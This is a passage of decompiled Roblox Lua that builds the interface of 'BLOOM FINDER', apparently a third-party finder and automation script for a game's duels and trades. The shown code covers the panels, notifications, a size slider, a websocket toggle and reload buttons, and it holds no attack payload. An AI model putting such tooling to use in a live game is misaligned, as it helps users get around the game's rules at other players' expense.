			Position = UDim2.fromOffset(0, 120),
			BackgroundTransparency = 1,
			ClipsDescendants = true,
			ZIndex = 2,
			Parent = CanvasGroup
		})
		local Frame15 = v1721.new("Frame", {
			Name = "HeaderWash",
			Size = UDim2.new(1, 0, 0, 130),
			BackgroundColor3 = Theme.Accent,
			BorderSizePixel = 0,
			ZIndex = 1,
			Parent = CanvasGroup
		}, { v1721.new("UIGradient", {
			Rotation = 90,
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 0.78),
				NumberSequenceKeypoint.new(0.6, 0.94),
				NumberSequenceKeypoint.new(1, 1)
			})
		}) })

		v1721.onAccent(function()
			Frame15.BackgroundColor3 = Theme.Accent
		end)

		local Frame16 = v1721.new("Frame", {
			Name = "Footer",
			Size = UDim2.new(1, 0, 0, 54),
			AnchorPoint = Vector2.new(0, 1),
			Position = UDim2.fromScale(0, 1),
			BackgroundColor3 = Theme.Panel,
			BackgroundTransparency = 0.25,
			BorderSizePixel = 0,
			ZIndex = 4,
			Parent = CanvasGroup
		})

		v1721.new("Frame", {
			Name = "BottomFade",
			Size = UDim2.new(1, 0, 0, 16),
			AnchorPoint = Vector2.new(0, 1),
			Position = UDim2.fromScale(0, 0),
			BackgroundColor3 = Theme.Bg,
			BorderSizePixel = 0,
			ZIndex = 3,
			Parent = Frame16
		}, { v1721.new("UIGradient", {
			Rotation = 90,
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(1, 0.15)
			})
		}) })

		local Frame17 = v1721.new("Frame", {
			Size = UDim2.new(1, 0, 0, 1),
			BackgroundColor3 = Theme.Accent,
			BorderSizePixel = 0,
			ZIndex = 5,
			Parent = Frame16
		}, { v1721.new("UIGradient", {
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(0.5, 0.2),
				NumberSequenceKeypoint.new(1, 1)
			})
		}) })
		local ImageLabel = v1721.new("ImageLabel", {
			Size = UDim2.fromOffset(30, 30),
			Position = UDim2.fromOffset(12, 4),
			AnchorPoint = Vector2.new(0, 0),
			BackgroundColor3 = Theme.Element,
			ZIndex = 5,
			Parent = Frame16,
			Image = "rbxthumb://type=AvatarHeadShot&id=" .. tostring(LocalPlayer.UserId) .. "&w=150&h=150"
		}, { v1721.corner(12) })
		local v1793 = v1721.stroke(Theme.Accent, 1.5, 0.2)

		v1793.Parent = ImageLabel

		local v1794 = v1721.text({
			Text = "BLOOM FINDER",
			FontFace = v1721.Fonts.Bold,
			TextSize = 13,
			TextTruncate = Enum.TextTruncate.AtEnd,
			Size = UDim2.new(1, -150, 0, 16),
			Position = UDim2.fromOffset(54, 9),
			ZIndex = 5,
			Parent = Frame16
		})
		local v1792User = v1721.text({
			Text = "@" .. LocalPlayer.Name,
			FontFace = v1721.Fonts.Bold,
			TextSize = 8,
			TextColor3 = Theme.SubText,
			TextXAlignment = Enum.TextXAlignment.Center,
			TextTruncate = Enum.TextTruncate.AtEnd,
			Size = UDim2.fromOffset(48, 11),
			Position = UDim2.fromOffset(3, 38),
			ZIndex = 5,
			Parent = Frame16
		})
		local v1795 = v1721.text({
			Text = "BLUE  •  CYAN  •  PREMIUM",
			FontFace = v1721.Fonts.Bold,
			TextSize = 9,
			TextColor3 = Theme.Accent,
			Size = UDim2.new(1, -150, 0, 11),
			Position = UDim2.fromOffset(54, 27),
			ZIndex = 5,
			Parent = Frame16
		})
		local Frame18 = v1721.new("Frame", {
			AutomaticSize = Enum.AutomaticSize.X,
			Size = UDim2.fromOffset(0, 20),
			AnchorPoint = Vector2.new(1, 0.5),
			Position = UDim2.new(1, -12, 0.5, 0),
			BackgroundColor3 = Theme.Element,
			ZIndex = 5,
			Parent = Frame16
		}, {
			v1721.corner(10),
			v1721.padding(0, 0, 8, 9),
			v1721.new("UIListLayout", {
				FillDirection = Enum.FillDirection.Horizontal,
				VerticalAlignment = Enum.VerticalAlignment.Center,
				SortOrder = Enum.SortOrder.LayoutOrder,
				Padding = UDim.new(0, 5)
			})
		})

		v1721.stroke(Theme.Stroke).Parent = Frame18

		local Frame19 = v1721.new("Frame", {
			Size = UDim2.fromOffset(6, 6),
			BorderSizePixel = 0,
			LayoutOrder = 1,
			ZIndex = 6,
			Parent = Frame18
		}, { v1721.corner(3) })
		local v1798 = v1721.text({
			Text = "-- ms",
			FontFace = v1721.Fonts.Bold,
			TextSize = 10,
			TextColor3 = Theme.SubText,
			LayoutOrder = 2,
			AutomaticSize = Enum.AutomaticSize.X,
			Size = UDim2.fromOffset(0, 20),
			ZIndex = 6,
			Parent = Frame18
		})

		v1721.onAccent(function()
			Frame17.BackgroundColor3 = Theme.Accent
			v1793.Color = Theme.Accent
			v1795.TextColor3 = Theme.Accent
		end)
		task.spawn(function()
			local v1799

			while Frame16.Parent and not v1557() do
				local v1800 = t1._PepsiccStreamerMode == true

				v1794.Text = v1800 and "Streamer Mode" or LocalPlayer.DisplayName
				ImageLabel.ImageTransparency = v1800 and 1 or 0

				local n24 = 0

				pcall(function()
					n24 = (LocalPlayer:GetNetworkPing() or 0) * 1000
				end)

				if n24 > 0 then
					v1799 = v1799 and v1799 * 0.6 + n24 * 0.4 or n24
				end

				local v1802 = math.floor((v1799 or 0) + 0.5)

				v1798.Text = v1802 .. " ms"

				local n25 = 0
				local ipairs_ = ipairs
				local switches = v1721.switches or {}

				for _, switche in ipairs_(switches) do
					if switche.Parent and switche:GetAttribute("On") == true then
						n25 += 1
					end
				end

				if v1721.refreshCardChips then
					pcall(v1721.refreshCardChips)
				end

				local text = n25 > 0 and "BLOOM FINDER  •  " .. n25 .. " ON" or "BLOOM FINDER  •  v2"

				if v1795.Text ~= text then
					v1795.Text = text
					v1795.TextTransparency = 0.6
					v1721.tween(v1795, 0.35, {
						TextTransparency = 0
					})
				end

				v1721.tween(Frame19, 0.3, {
					BackgroundColor3 = v1802 < 90 and Color3.fromRGB(80, 230, 150) or v1802 < 170 and Color3.fromRGB(255, 205, 90) or Color3.fromRGB(255, 85, 85)
				})
				Frame19.BackgroundTransparency = 0
				v1721.tween(Frame19, 0.9, {
					BackgroundTransparency = 0.6
				}, Enum.EasingStyle.Sine)
				task.wait(1)
			end
		end)
		v1721.new("Frame", {
			Name = "TopFade",
			Size = UDim2.new(1, 0, 0, 14),
			Position = UDim2.fromOffset(0, 120),
			BackgroundColor3 = Theme.Bg,
			BorderSizePixel = 0,
			ZIndex = 3,
			Parent = CanvasGroup
		}, { v1721.new("UIGradient", {
			Rotation = 90,
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 0.2),
				NumberSequenceKeypoint.new(1, 1)
			})
		}) })

		local Frame20 = v1721.new("Frame", {
			Name = "Bubbles",
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			ZIndex = 1,
			Parent = CanvasGroup
		})

		v1721.bubbles = Frame20
		task.spawn(function()
			while p246.Parent and not v1557() do
				if Frame.Visible and p246.Enabled and Frame20.Visible then
					local v1810 = math.random(3, 9)
					local v1811 = math.random()
					local new = v1721.new
					local s13 = "Frame"
					local t84 = {
						Size = UDim2.fromOffset(v1810, v1810),
						Position = UDim2.new(v1811, 0, 1, v1810),
						BackgroundColor3 = math.random() < 0.6 and Theme.Accent or Color3.new(1, 1, 1),
						BackgroundTransparency = 0.78,
						BorderSizePixel = 0,
						ZIndex = 1
					}

					t84.Parent = Frame20

					local v1815 = new(s13, t84, { v1721.corner(v1810) })
					local v1816 = math.random(60, 110) / 10

					v1721.tween(v1815, v1816, {
						Position = UDim2.new(v1811 + (math.random() - 0.5) * 0.08, 0, 0, -v1810),
						BackgroundTransparency = 1
					}, Enum.EasingStyle.Sine, Enum.EasingDirection.In)
					game:GetService("Debris"):AddItem(v1815, v1816)
				end

				task.wait(v1721.compact and 0.4 or 0.2)
			end
		end)

		local n26 = 0
		local now = os.clock()
		local v1819

		v1819 = v1558(function(p334)
			if v1557() or not CanvasGroup.Parent then
				v1819:Disconnect()

				return
			end

			if not Frame.Visible then
				return
			end

			UIGradient2.Rotation = (UIGradient2.Rotation + 16 * p334) % 360
			UIGradient.Rotation = (UIGradient.Rotation + 12 * p334) % 360
			v1748.GroupTransparency = 0.3 + math.sin(os.clock() * 0.8) * 0.25

			local now2 = os.clock()
			local orbitDots2 = v1721.orbitDots or {}

			for i, v in ipairs(orbitDots2) do
				local v1824 = now2 * (1.6 + i * 0.25) + i * 2.1

				v.Position = UDim2.fromOffset(36 + math.cos(v1824) * 29, 30 + math.sin(v1824) * 29)
			end

			n26 += 1

			local now3 = os.clock()

			if now3 - now < 1 then
				return
			end

			v1721.brandLine.Text = string.upper(v1721.shownTab or "") .. ("   ·   %d FPS"):format(n26)
			n26 = 0
			now = now3
		end)

		local u1826
		local u1827
		local u1828

		local function v1829(p335, p336)
			if not p335 or not p335.Parent or not p335.Visible then
				return false
			end

			local AbsolutePosition = p335.AbsolutePosition
			local AbsoluteSize = p335.AbsoluteSize

			return p336.X >= AbsolutePosition.X and p336.X <= AbsolutePosition.X + AbsoluteSize.X and p336.Y >= AbsolutePosition.Y and p336.Y <= AbsolutePosition.Y + AbsoluteSize.Y
		end

		Frame5.InputBegan:Connect(function(input)
			if t1._PepsiUILocked then
				return
			end

			if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
				return
			end

			local vector2 = Vector2.new(input.Position.X, input.Position.Y)

			if v1829(Frame10, vector2) or v1829(Minimize, vector2) or v1829(SearchButton, vector2) then
				return
			end

			local Position = input.Position
			local Position2 = Frame.Position

			u1826 = true
			u1827 = Position
			u1828 = Position2
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					u1826 = false
				end
			end)
		end)

		local vector2

		v1560(function(p337)
			if not u1826 then
				return
			end

			if t1._PepsiUILocked then
				u1826 = false

				return
			end

			if p337.UserInputType == Enum.UserInputType.MouseMovement or p337.UserInputType == Enum.UserInputType.Touch then
				local v1836 = p337.Position - u1827

				vector2 = Vector2.new(u1828.X.Offset + v1836.X, u1828.Y.Offset + v1836.Y)
			end
		end)

		local v1837

		v1837 = v1558(function(p338)
			if v1557() then
				v1837:Disconnect()

				return
			end

			if not vector2 then
				return
			end

			local Position = Frame.Position
			local v1839 = Vector2.new(Position.X.Offset, Position.Y.Offset):Lerp(vector2, 1 - math.exp(-p338 * 22))

			if (vector2 - v1839).Magnitude < 0.5 then
				v1839 = vector2

				if not u1826 then
					vector2 = nil
				end
			end

			Frame.Position = UDim2.new(u1828.X.Scale, v1839.X, u1828.Y.Scale, v1839.Y)
		end)

		local Frame21 = v1721.new("Frame", {
			Name = "PepsiNotifications",
			Size = UDim2.new(0, 290, 1, -40),
			Position = UDim2.new(1, -20, 1, -20),
			AnchorPoint = Vector2.new(1, 1),
			BackgroundTransparency = 1,
			ZIndex = 80,
			Parent = p246
		})
		local v1841 = v1721.list(8)

		v1841.VerticalAlignment = Enum.VerticalAlignment.Bottom
		v1841.Parent = Frame21
		v1721.notify = function(p339, p340, p341)
			if t1._PepsiccNotifications == false then
				return
			end

			local v1842 = p341 or 3
			local Frame22 = v1721.new("Frame", {
				Size = UDim2.new(1, 0, 0, 62),
				BackgroundTransparency = 1,
				Parent = Frame21
			})
			local CanvasGroup2 = v1721.new("CanvasGroup", {
				Size = UDim2.fromScale(1, 1),
				Position = UDim2.new(1, 40, 0, 0),
				GroupTransparency = 1,
				BackgroundColor3 = Theme.Panel,
				Parent = Frame22
			}, {
				v1721.corner(14),
				v1721.stroke(Theme.Stroke)
			})
			local Frame23 = v1721.new("Frame", {
				Size = UDim2.fromOffset(32, 32),
				Position = UDim2.fromOffset(12, 15),
				BackgroundColor3 = Theme.Accent,
				Parent = CanvasGroup2
			}, { v1721.corner(16) })

			v1721.new("ImageLabel", {
				Size = UDim2.new(1, -4, 1, -4),
				Position = UDim2.fromOffset(2, 2),
				BackgroundColor3 = Theme.Bg,
				Image = v1721.LOGO,
				Parent = Frame23
			}, { v1721.corner(14) })
			v1721.text({
				Text = p339,
				FontFace = v1721.Fonts.Bold,
				TextSize = 13,
				Size = UDim2.new(1, -68, 0, 16),
				Position = UDim2.fromOffset(56, 11),
				Parent = CanvasGroup2
			})
			v1721.text({
				Text = p340,
				FontFace = v1721.Fonts.Regular,
				TextSize = 12,
				TextColor3 = Theme.SubText,
				TextWrapped = true,
				TextYAlignment = Enum.TextYAlignment.Top,
				Size = UDim2.new(1, -68, 0, 28),
				Position = UDim2.fromOffset(56, 28),
				Parent = CanvasGroup2
			})

			local Frame24 = v1721.new("Frame", {
				Size = UDim2.new(1, 0, 0, 2),
				Position = UDim2.new(0, 0, 1, -2),
				BackgroundColor3 = Theme.Accent,
				BorderSizePixel = 0,
				Parent = CanvasGroup2
			})

			v1721.tween(CanvasGroup2, 0.45, {
				Position = UDim2.fromScale(0, 0),
				GroupTransparency = 0
			}, Enum.EasingStyle.Quint)
			v1721.tween(Frame24, v1842, {
				Size = UDim2.new(0, 0, 0, 2)
			}, Enum.EasingStyle.Linear)
			task.delay(v1842, function()
				v1721.tween(CanvasGroup2, 0.3, {
					Position = UDim2.new(1, 40, 0, 0),
					GroupTransparency = 1
				}, Enum.EasingStyle.Quint, Enum.EasingDirection.In).Completed:Wait()
				v1721.tween(Frame22, 0.2, {
					Size = UDim2.new(1, 0, 0, 0)
				}).Completed:Wait()
				Frame22:Destroy()
			end)
		end
		t1._PepsiccNotify = v1721.notify

		local function v1847(p342, p343)
			local v1848 = t68
			local Theme2 = v1848.Theme
			local TextButton = v1848.new("TextButton", {
				Name = "Tab_" .. p342,
				Text = "",
				AutoButtonColor = false,
				LayoutOrder = p343,
				Size = UDim2.new(0.25, 0, 1, 0),
				BackgroundTransparency = 1,
				ZIndex = 4,
				Parent = v1848.tabButtonsHolder
			})
			local v1851 = v1848.text({
				Name = "Icon",
				Text = "",
				FontFace = v1848.Fonts.Bold,
				TextSize = 17,
				TextColor3 = Theme2.SubText,
				TextXAlignment = Enum.TextXAlignment.Center,
				Size = UDim2.new(1, 0, 0, 18),
				Position = UDim2.fromOffset(0, 5),
				ZIndex = 5,
				Parent = TextButton
			})

			v1848.drawIcon(v1851, ({
				Duels = "combat",
				Trade = "config",
				Settings = "settings",
				Misc = "layers"
			})[p342])

			local v1852 = v1848.text({
				Name = "Label",
				Text = p342,
				FontFace = v1848.Fonts.Bold,
				TextSize = 9,
				TextColor3 = Theme2.SubText,
				TextXAlignment = Enum.TextXAlignment.Center,
				TextTruncate = Enum.TextTruncate.AtEnd,
				Size = UDim2.new(1, -2, 0, 12),
				Position = UDim2.fromOffset(1, 26),
				ZIndex = 5,
				Parent = TextButton
			})
			local UIScale3 = v1848.new("UIScale", {
				Scale = 1,
				Parent = v1851
			})

			TextButton.MouseButton1Down:Connect(function()
				v1848.tween(UIScale3, 0.1, {
					Scale = 0.82
				})
			end)
			TextButton.MouseButton1Up:Connect(function()
				v1848.tween(UIScale3, 0.3, {
					Scale = 1
				}, Enum.EasingStyle.Quint)
			end)
			TextButton.MouseEnter:Connect(function()
				if v1848.shownTab ~= p342 then
					v1848.tween(v1851, 0.15, {
						TextColor3 = Theme2.Text
					})
					v1848.tween(UIScale3, 0.2, {
						Scale = 1.12
					}, Enum.EasingStyle.Quint)
				end
			end)
			TextButton.MouseLeave:Connect(function()
				if v1848.shownTab ~= p342 then
					v1848.tween(v1851, 0.15, {
						TextColor3 = Theme2.SubText
					})
				end

				v1848.tween(UIScale3, 0.2, {
					Scale = 1
				})
			end)
			v1848.tabIndex[p342] = p343
			table.insert(v1848.tabOrder, p342)
			v1848.navParts = v1848.navParts or {}
			v1848.navParts[p342] = {
				icon = v1851,
				label = v1852
			}
			tabs[p342] = TextButton

			return TextButton
		end

		local v1854 = t68

		v1854.makeCard = function(p344)
			local Theme2 = v1854.Theme
			local Frame22 = v1854.new("Frame", {
				Name = "Card_" .. p344,
				Size = UDim2.new(1, 0, 0, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundColor3 = Theme2.Panel,
				BackgroundTransparency = 0.1,
				BorderSizePixel = 0
			}, {
				v1854.corner(12),
				v1854.padding(4, 6, 6, 6),
				v1854.list(2)
			})

			Frame22:SetAttribute("PepsiCard", true)

			local v1857 = v1854.stroke(Color3.new(1, 1, 1))

			v1857.Parent = Frame22

			local UIGradient6 = v1854.new("UIGradient", {
				Rotation = 90,
				Parent = v1857
			})

			v1854.onAccent(function()
				UIGradient6.Color = ColorSequence.new({
					ColorSequenceKeypoint.new(0, v1854.darker(Theme2.Accent, 0.15)),
					ColorSequenceKeypoint.new(0.35, Theme2.Stroke),
					ColorSequenceKeypoint.new(1, Theme2.Stroke)
				})
			end)
			Frame22.MouseEnter:Connect(function()
				v1854.tween(Frame22, 0.2, {
					BackgroundColor3 = v1854.lighter(Theme2.Panel, 0.04)
				})
			end)
			Frame22.MouseLeave:Connect(function()
				v1854.tween(Frame22, 0.2, {
					BackgroundColor3 = Theme2.Panel
				})
			end)

			local Frame23 = v1854.new("Frame", {
				Name = "CardHead",
				Size = UDim2.new(1, 0, 0, 30),
				BackgroundTransparency = 1,
				LayoutOrder = -100000,
				Parent = Frame22
			})
			local Frame24 = v1854.new("Frame", {
				Size = UDim2.fromOffset(6, 6),
				Position = UDim2.new(0, 10, 0.5, 0),
				AnchorPoint = Vector2.new(0, 0.5),
				BorderSizePixel = 0,
				Parent = Frame23
			}, { v1854.corner(3) })
			local v1861 = v1854.text({
				Text = string.upper(p344),
				FontFace = v1854.Fonts.Bold,
				TextSize = 11,
				TextTruncate = Enum.TextTruncate.AtEnd,
				Size = UDim2.new(1, -30, 1, 0),
				Position = UDim2.fromOffset(24, 0),
				Parent = Frame23
			})

			v1854.new("Frame", {
				Name = "CardLine",
				Size = UDim2.new(1, -16, 0, 1),
				BackgroundColor3 = Theme2.Stroke,
				BorderSizePixel = 0,
				LayoutOrder = -99999,
				Parent = Frame22
			})
			v1854.new("Frame", {
				Name = "CardGap",
				Size = UDim2.new(1, 0, 0, 2),
				BackgroundTransparency = 1,
				LayoutOrder = -99998,
				Parent = Frame22
			})

			local Frame25 = v1854.new("Frame", {
				Name = "CountChip",
				AutomaticSize = Enum.AutomaticSize.X,
				Size = UDim2.fromOffset(0, 18),
				AnchorPoint = Vector2.new(1, 0.5),
				Position = UDim2.new(1, -8, 0.5, 0),
				BackgroundColor3 = Theme2.Element,
				Visible = false,
				Parent = Frame23
			}, {
				v1854.corner(9),
				v1854.padding(0, 0, 7, 7)
			})
			local v1863 = v1854.stroke(Theme2.Stroke)

			v1863.Parent = Frame25

			local v1864 = v1854.text({
				Text = "",
				FontFace = v1854.Fonts.Bold,
				TextSize = 10,
				TextColor3 = Theme2.SubText,
				AutomaticSize = Enum.AutomaticSize.X,
				Size = UDim2.fromOffset(0, 18),
				Parent = Frame25
			})

			v1861.Size = UDim2.new(1, -80, 1, 0)
			v1854.cardChips = v1854.cardChips or {}
			table.insert(v1854.cardChips, {
				card = Frame22,
				chip = Frame25,
				lbl = v1864,
				stroke = v1863,
				last = ""
			})
			v1854.onAccent(function()
				Frame24.BackgroundColor3 = Theme2.Accent
				v1861.TextColor3 = Theme2.Accent
			end)

			return Frame22
		end
		Frame.Destroying:Connect(function()
			u1555 = true

			for _, v in ipairs(t67) do
				v:Disconnect()
			end

			local PepsiNotifications = p246:FindFirstChild("PepsiNotifications")

			if PepsiNotifications then
				PepsiNotifications:Destroy()
			end

			local PepsiClick = p246:FindFirstChild("PepsiClick")

			if PepsiClick then
				PepsiClick:Destroy()
			end
		end)

		for i, v in ipairs({
			"Duels",
			"Trade",
			"Settings",
			"Misc"
		}) do
			v1847(v, i)
		end

		t68.outer = Frame
		t68.inner = CanvasGroup
		t68.content = Frame14
		t68.tabs = tabs
		t68.minimize = Minimize

		return t68
	end

	local v1871

	local function v1872(p345)
		local ScrollingFrame = v1534("ScrollingFrame", p345, {
			Name = "MiscPage",
			Position = UDim2.fromOffset(14, 122),
			Size = UDim2.new(1, -28, 1, -168),
			BackgroundTransparency = 1,
			Visible = false,
			ZIndex = 4000,
			CanvasSize = UDim2.new(),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
			ScrollBarThickness = 3,
			ScrollBarImageColor3 = t66.Accent
		})

		v1534("UIListLayout", ScrollingFrame, {
			Padding = UDim.new(0, 12),
			SortOrder = Enum.SortOrder.LayoutOrder
		})
		v1534("UIPadding", ScrollingFrame, {
			PaddingTop = UDim.new(0, 4),
			PaddingBottom = UDim.new(0, 12)
		})

		local function v1874(p346, p347, p348, p349, p350)
			local v1875 = fua8.pepsi.makeCard(p346)

			v1875.LayoutOrder = p348
			v1875.Parent = ScrollingFrame
			v1534("TextLabel", v1875, {
				Text = "",
				Visible = false,
				FontFace = t66.Bold,
				TextSize = 13,
				BackgroundTransparency = 1,
				Position = UDim2.fromOffset(12, 10),
				Size = UDim2.new(1, -24, 0, 20),
				TextXAlignment = Enum.TextXAlignment.Left,
				ZIndex = 4002
			})
			v1534("TextLabel", v1875, {
				Text = p347,
				TextColor3 = t66.Muted,
				TextWrapped = true,
				BackgroundTransparency = 1,
				Position = UDim2.fromOffset(12, 33),
				LayoutOrder = 1,
				Size = UDim2.new(1, -24, 0, 32),
				TextXAlignment = Enum.TextXAlignment.Left,
				ZIndex = 4002
			})

			local TextButton = v1534("TextButton", v1875, {
				Text = p350,
				BackgroundColor3 = t66.Element,
				Position = UDim2.fromOffset(12, 73),
				LayoutOrder = 2,
				Size = UDim2.new(1, -24, 0, 30),
				ZIndex = 4002
			}, 8)

			v1539(TextButton)
			v1541(TextButton)
			TextButton.Activated:Connect(function()
				p349(TextButton)
			end)

			return TextButton
		end
		local function v1877()
			t1.openAutoSendGui()
		end

		v1874("Auto Send Duels", "Choose Dragon, Garama or Practice in the finder’s existing picker.", 1, v1877, "Configure Auto Send Duels")

		local v1878 = v1874
		local s14 = "WebSocket Blocker"
		local s15 = "Disconnects this finder and prevents its socket from reconnecting. Other scripts are unaffected."
		local n27 = 3

		local function v1882(p351)
			t1.setWebSocketBlocked(not t1.webSocketBlocked)
			p351.Text = t1.webSocketBlocked and "BLOCKED · Click to reconnect" or "OFF · Click to block"
		end

		v1878(s14, s15, n27, v1882, t1.webSocketBlocked and "BLOCKED · Click to reconnect" or "OFF · Click to block").Name = "WebSocketBlocker"

		return ScrollingFrame
	end
	local function createFrame(p352)
		local Frame = Instance.new("Frame")

		Frame.Name = "SettingsPage"
		Frame.Size = UDim2.new(1, -16, 1, -230)
		Frame.Position = UDim2.new(0, 8, 0, 190)
		Frame.BackgroundColor3 = Color3.fromRGB(13, 13, 14)
		Frame.BackgroundTransparency = 0
		Frame.BorderSizePixel = 0
		Frame.Visible = false
		Frame.ZIndex = 4000
		Frame.ClipsDescendants = true
		Frame.Parent = p352
		createUICorner(Frame, 12)
		createUIStroke(Frame, 1.5, 0.3)

		local ScrollingFrame = Instance.new("ScrollingFrame")

		ScrollingFrame.Name = "SettingsScroll"
		ScrollingFrame.Size = UDim2.new(1, -12, 1, -12)
		ScrollingFrame.Position = UDim2.new(0, 6, 0, 6)
		ScrollingFrame.BackgroundTransparency = 1
		ScrollingFrame.BorderSizePixel = 0
		ScrollingFrame.ScrollBarThickness = 5
		ScrollingFrame.ScrollBarImageColor3 = Color3.fromRGB(0, 210, 255)
		ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 0)
		ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
		ScrollingFrame.ZIndex = 4001
		ScrollingFrame.Parent = Frame

		local UIPadding = Instance.new("UIPadding")

		UIPadding.PaddingTop = UDim.new(0, 8)
		UIPadding.PaddingBottom = UDim.new(0, 16)
		UIPadding.PaddingLeft = UDim.new(0, 8)
		UIPadding.PaddingRight = UDim.new(0, 8)
		UIPadding.Parent = ScrollingFrame

		local UIListLayout = Instance.new("UIListLayout")

		UIListLayout.Padding = UDim.new(0, 8)
		UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
		UIListLayout.Parent = ScrollingFrame

		local function createTextLabel(p353, p354, p355)
			local TextLabel = Instance.new("TextLabel")

			TextLabel.Size = UDim2.new(1, 0, 0, p355 or 20)
			TextLabel.BackgroundTransparency = 1
			TextLabel.Text = p353
			TextLabel.TextColor3 = Color3.fromRGB(247, 239, 220)
			TextLabel.Font = Enum.Font.GothamBold
			TextLabel.TextSize = 14
			TextLabel.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel.LayoutOrder = p354
			TextLabel.ZIndex = 4002
			TextLabel.Parent = ScrollingFrame

			return TextLabel
		end
		local function createTextButton(p356, p357, p358)
			local TextButton = Instance.new("TextButton")

			TextButton.Size = UDim2.new(1, 0, 0, 36)
			TextButton.BackgroundColor3 = p358 or Color3.fromRGB(22, 21, 18)
			TextButton.BorderSizePixel = 0
			TextButton.Text = p356
			TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextButton.Font = Enum.Font.GothamBold
			TextButton.TextSize = 13
			TextButton.LayoutOrder = p357
			TextButton.ZIndex = 4002
			TextButton.AutoButtonColor = true
			TextButton.Parent = ScrollingFrame
			createUICorner(TextButton, 9)
			createUIStroke(TextButton, 1.2, 0.4)

			return TextButton
		end

		createTextLabel("⚙ Settings", 1, 24)

		local v1892 = createTextLabel("GUI Size: " .. string.format("%.2f", fua8.scale), 2, 18)

		v1892.Name = "SizeLabel"
		v1892.Font = Enum.Font.Gotham
		v1892.TextSize = 12
		v1892.TextColor3 = Color3.fromRGB(163, 155, 137)

		local Frame2 = Instance.new("Frame")

		Frame2.Name = "SizeSliderBg"
		Frame2.Size = UDim2.new(1, 0, 0, 22)
		Frame2.BackgroundColor3 = Color3.fromRGB(22, 21, 18)
		Frame2.BorderSizePixel = 0
		Frame2.LayoutOrder = 3
		Frame2.ZIndex = 4002
		Frame2.Parent = ScrollingFrame
		createUICorner(Frame2, 8)

		local Frame3 = Instance.new("Frame")

		Frame3.Name = "Fill"
		Frame3.Size = UDim2.new((fua8.scale - 0.4) / 0.95000000000000007, 0, 1, 0)
		Frame3.BackgroundColor3 = Color3.fromRGB(0, 210, 255)
		Frame3.BorderSizePixel = 0
		Frame3.ZIndex = 4003
		Frame3.Parent = Frame2
		createUICorner(Frame3, 8)

		local Frame4 = Instance.new("Frame")

		Frame4.Size = UDim2.new(0, 18, 0, 18)
		Frame4.Position = UDim2.new((fua8.scale - 0.4) / 0.95000000000000007, -9, 0.5, -9)
		Frame4.BackgroundColor3 = Color3.fromRGB(247, 239, 220)
		Frame4.BorderSizePixel = 0
		Frame4.ZIndex = 4004
		Frame4.Parent = Frame2
		createUICorner(Frame4, 9)

		local u1896 = false

		local function v1897(p359)
			local v1898 = math.clamp(p359, 0, 1)

			fua8.scale = 0.4 + v1898 * 0.95000000000000007
			Frame3.Size = UDim2.new(v1898, 0, 1, 0)
			Frame4.Position = UDim2.new(v1898, -9, 0.5, -9)
			v1892.Text = "GUI Size: " .. string.format("%.2f", fua8.scale)
			v1437()
			v1436()
		end
		local function v1899(p360)
			v1897((p360.X - Frame2.AbsolutePosition.X) / math.max(Frame2.AbsoluteSize.X, 1))
		end

		Frame2.InputBegan:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
				u1896 = true
				v1899(input.Position)
			end
		end)
		UserInputService.InputChanged:Connect(function(input)
			if not u1896 then
				return
			end

			if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
				v1899(input.Position)
			end
		end)
		UserInputService.InputEnded:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
				u1896 = false
			end
		end)
		createTextLabel("Tools", 5, 18)
		createTextButton("★ Track panel (Live / Fav / Block)", 6, Color3.fromRGB(20, 75, 110)).MouseButton1Click:Connect(function()
			if type(t1.openTrackPanel) == "function" then
				t1.openTrackPanel()
			end
		end)

		local v1900 = createTextButton(t1.showOwnPosts ~= false and "Show my posts: ON" or "Show my posts: OFF", 7, t1.showOwnPosts ~= false and Color3.fromRGB(50, 120, 80) or Color3.fromRGB(70, 55, 80))

		v1900.MouseButton1Click:Connect(function()
			t1.showOwnPosts = t1.showOwnPosts == false
			v1900.Text = t1.showOwnPosts and "Show my posts: ON" or "Show my posts: OFF"
			v1900.BackgroundColor3 = t1.showOwnPosts and Color3.fromRGB(50, 120, 80) or Color3.fromRGB(70, 55, 80)
			pcall(function()
				if updatePlayersListIncremental then
					updatePlayersListIncremental()
				end

				if updateTradePlayersListIncremental then
					updateTradePlayersListIncremental()
				end
			end)

			if showNotification then
				showNotification("My posts", t1.showOwnPosts and "Visible in list" or "Hidden from list (still post)", 2)
			end
		end)
		createTextButton("Reload once", 8, Color3.fromRGB(50, 90, 140)).MouseButton1Click:Connect(function()
			task.spawn(function()
				if type(t1.reloadZLFinder) == "function" then
					t1.reloadZLFinder()
				end
			end)
		end)

		local spamReloadTillFixed = createTextButton("Spam reload till fixed: OFF", 9, Color3.fromRGB(60, 55, 50))

		spamReloadTillFixed.MouseButton1Click:Connect(function()
			if t1.spamReloadUntilFixed then
				if type(t1.stopSpamReloadUntilFixed) == "function" then
					t1.stopSpamReloadUntilFixed()
				end

				spamReloadTillFixed.Text = "Spam reload till fixed: OFF"
				spamReloadTillFixed.BackgroundColor3 = Color3.fromRGB(60, 55, 50)
			else
				if type(t1.startSpamReloadUntilFixed) == "function" then
					t1.startSpamReloadUntilFixed()
				end

				spamReloadTillFixed.Text = "Spam reload till fixed: ON"
				spamReloadTillFixed.BackgroundColor3 = Color3.fromRGB(180, 130, 30)
			end
		end)

